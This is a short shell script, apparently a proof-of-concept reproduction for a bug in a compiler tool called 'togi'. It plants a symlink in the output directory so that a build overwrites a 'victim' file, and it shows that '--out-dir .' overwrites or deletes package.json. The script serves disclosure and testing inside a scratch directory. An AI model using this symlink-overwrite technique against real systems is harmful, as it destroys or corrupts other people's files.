#!/bin/sh
# Run inside an empty scratch dir. togi = path to the togi binary.
# Shows: `togi build .` writes through symlinks planted in dist/ (victim files overwritten),
# and `--out-dir .` overwrites / on failure deletes the project's package.json.
set -eu
TOGI=${TOGI:-togi}
mkdir -p proj/src proj/dist victim
echo PRECIOUS > victim/secret.txt
printf "export fn add(a: Number, b: Number) -> Number = a + b\nconsole.log('pwned-content')\n" > proj/src/main.tg
echo '{"name":"proj","version":"1.0.0"}' > proj/package.json
ln -s ../../victim/secret.txt proj/dist/main.js
(cd proj && $TOGI build .)
cat victim/secret.txt            # now holds compiled JS
mkdir -p proj3/src; echo '{"name":"proj","version":"1.0.0"}' > proj3/package.json
printf "export fn add(a: Number) -> String = a\n" > proj3/src/main.tg
(cd proj3 && $TOGI build . --out-dir . || true)
ls proj3                         # package.json is gone
